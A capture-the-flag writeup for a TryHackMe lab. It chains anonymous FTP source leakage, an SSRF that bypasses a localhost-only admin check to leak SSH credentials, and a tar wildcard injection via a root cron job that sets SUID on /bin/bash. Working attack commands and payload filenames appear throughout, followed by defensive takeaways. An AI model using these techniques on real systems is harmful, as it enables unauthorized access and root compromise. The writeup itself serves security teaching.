# TryHackMe — Volt Labs (URL Preview) Writeup

## Overview

A web application penetration test against **Volt Labs**, a staging "URL Preview" service. The chain begins with an anonymous FTP server leaking the application's source code, which reveals a **Server-Side Request Forgery (SSRF)** flaw in the URL fetcher. The SSRF is used to reach an internal, IP-restricted admin endpoint that leaks SSH credentials. After logging in, enumeration uncovers a root cron job running `tar` with an unquoted wildcard in a user-writable directory, exploited via **tar wildcard injection** to escalate to root.

- **Room:** Volt Labs — URL Preview (host `coldstart`)
- **Difficulty:** Medium
- **Target services:** FTP (21), SSH (22), HTTP/gunicorn (80)

---

## Step 1: Reconnaissance

Initial service scan:

```bash
nmap -sC -sV <TARGET_IP>
```

|Port|Service|Version|Notes|
|---|---|---|---|
|21|FTP|vsftpd 3.0.5|**Anonymous login allowed** — `pub` directory present|
|22|SSH|OpenSSH 9.6p1 (Ubuntu)|Needs credentials|
|80|HTTP|gunicorn (Flask)|"URL Preview - Volt Labs" — a server-side URL fetcher (SSRF candidate)|

Two immediate leads: anonymous FTP, and a web app whose entire purpose is fetching user-supplied URLs.

---

## Step 2: Anonymous FTP — Source Code Disclosure

The FTP server allowed anonymous access, and `pub/` contained a backup archive:

```bash
wget -r ftp://anonymous:anonymous@<TARGET_IP>/pub/
tar -xzvf backup.tar.gz -C loot
```

Inside was the full application source:

```
voltlabs-preview/
├── README.md
├── app.py
└── requirements.txt
```

The README gave away the internal design:

> Admin routes are gated by source-IP check (localhost only).

Having the source turned the rest of the box into a white-box exercise.

---

## Step 3: Source Analysis — Locating the SSRF

Reading `app.py` revealed the exact logic of the `/preview` endpoint:

```python
ALLOWED_HOSTS = {"kestrel.thm"}   # resolves to 127.0.0.1 via /etc/hosts

@app.route("/preview")
def preview():
    target = request.args.get("url", "")
    host = (urlparse(target).hostname or "").lower()
    if host not in ALLOWED_HOSTS:
        return "Host not in the approved internal allow-list.", 403
    r = requests.get(target, timeout=3)   # fetch happens here
    ...
```

Two design flaws combined into a full exploit:

1. **The allow-list only checks the hostname** — no scheme, port, or path restriction. Any URL whose hostname is `kestrel.thm` is fetched, and `kestrel.thm` points to `127.0.0.1`. This means the server can be made to request **any port and path on its own localhost** (the SSRF).
    
2. **The admin routes trust the source IP:**
    

```python
@app.route("/admin/<path:p>")
def admin(p="index"):
    if not request.remote_addr.startswith("127."):
        abort(403)
    if p == "notes":
        with open("/opt/voltlabs-preview/admin_notes.txt") as f:
            return "<pre>" + f.read() + "</pre>"
```

The admin area is blocked unless the request comes from `127.*`. Externally that's impossible — **but a request made _through the SSRF_ originates from the server itself (127.0.0.1)**, satisfying the check.

Chaining the two: fetch `http://kestrel.thm/admin/notes` via `/preview`, and the server reads its own admin notes file and hands it back.

---

## Step 4: SSRF Exploitation — Credential Disclosure

```bash
curl -s "http://<TARGET_IP>/preview?url=http://kestrel.thm/admin/notes"
```

The response contained the internal admin notes:

```
=== INTERNAL ===
SSH access for staging:
  user: webdev
  pass: V0ltLabs#summer
- Mara
```

The IP-gated admin endpoint was reached indirectly, leaking working SSH credentials.

---

## Step 5: Foothold — SSH as webdev

```bash
ssh webdev@<TARGET_IP>
# password: V0ltLabs#summer
```

This granted a shell as `webdev` (host `coldstart`) and the **user flag**. Initial privilege checks:

- `sudo -l` → no sudo rights.
- SUID scan → `/usr/bin/mount` (impractical here); capabilities → only `ping`/`mtr` (`cap_net_raw`, not useful).
- `/opt/voltlabs-preview/` → all root-owned and not writable.

None of the usual quick wins applied, so enumeration moved to scheduled jobs.

---

## Step 6: Privilege Escalation — tar Wildcard Injection

A non-default cron file stood out in `/etc/cron.d/`:

```bash
cat /etc/cron.d/voltlabs-backup
```

```
# Volt Labs staging backup - runs as root
* * * * * root cd /opt/backups && tar czf /var/backups/uploads.tgz *
```

Every minute, **root** runs `tar` with an unquoted `*` inside `/opt/backups`. Checking that directory:

```bash
ls -la /opt/backups
# drwxrwx--- 2 webdev webdev ... /opt/backups   ← writable by webdev
```

All three conditions for a **tar wildcard (checkpoint) injection** were met: the wildcard expands to whatever files are in the directory, the directory is user-writable, and the job runs as root.

`tar` treats certain filenames beginning with `--` as command-line options. By creating files whose _names_ are tar options, `tar` can be made to execute an arbitrary command:

```bash
cd /opt/backups

# payload: flag /bin/bash as SUID root
cat > privesc.sh <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x privesc.sh

# filenames that tar reads as options, triggering the payload
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh privesc.sh"
```

When the cron fired (within 60 seconds), the wildcard fed those "filenames" to `tar` as `--checkpoint=1 --checkpoint-action=exec=sh privesc.sh`, and `tar` — running as root — executed the script.

### Becoming Root

```bash
ls -la /bin/bash
# -rwsr-sr-x 1 root root ... /bin/bash    ← SUID bit now set

/bin/bash -p     # -p preserves the elevated (root) privileges
id
# euid=0(root)
cat /root/root.txt
```

**User flag:** `THM{...}` **Root flag:** `THM{...}`

---

## Exploitation Chain

```
Anonymous FTP  →  backup.tar.gz (application source)
    ↓
Source review reveals SSRF (hostname-only allow-list, kestrel.thm → 127.0.0.1)
    ↓
SSRF to /admin/notes bypasses the 127.* source-IP gate
    ↓
admin_notes.txt leaks SSH credentials (webdev)
    ↓
SSH foothold as webdev  →  user flag
    ↓
Root cron: tar czf ... *  in a webdev-writable directory
    ↓
tar wildcard (checkpoint) injection  →  SUID /bin/bash
    ↓
/bin/bash -p  →  root  →  root flag
```

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|Anonymous FTP with source backup|FTP `pub/`|Full source code disclosure|
|SSRF (hostname-only allow-list)|`/preview?url=`|Fetch arbitrary localhost ports/paths|
|Source-IP trust for auth|`/admin/` routes|SSRF bypasses the "localhost only" gate|
|Credentials in a readable file|`admin_notes.txt`|SSH access as webdev|
|Root cron with wildcard `tar`|`/etc/cron.d/voltlabs-backup`|Privilege escalation to root|
|User-writable job directory|`/opt/backups`|Enables the wildcard injection|

---

## Key Takeaways

- **Leaked source turns a black box white.** The anonymous FTP backup handed over `app.py`, which mapped out both the SSRF and the admin IP check. Always grab and read any recovered source before touching the live app.
- **A hostname allow-list is not SSRF protection.** Checking only `urlparse(url).hostname` ignores scheme, port, and path — and when the "allowed" hostname resolves to localhost, the fetcher becomes a proxy into every internal service on the box.
- **Source-IP checks are trivially bypassed by SSRF.** "Localhost only" means nothing when an attacker can make the server issue the request to itself. Gate sensitive endpoints with real authentication, not the request's origin address.
- **Never store credentials in plaintext notes** reachable by the application, even "internal" ones — the SSRF turned an internal file into a public one.
- **Never run `tar *` (or any wildcard) as root in a writable directory.** The wildcard expands filenames into arguments, and `tar`'s `--checkpoint-action` runs commands. Quote paths, use `--` to end option parsing, or list files explicitly (`tar czf out.tgz ./`), and never let unprivileged users write to a directory a root job iterates over.
- **`chmod +s` on a root-owned binary = instant root for anyone.** The SUID bit runs a file as its owner regardless of who launches it; `/bin/bash -p` then preserves that power. It's why a root SUID shell is one of the most dangerous misconfigurations possible.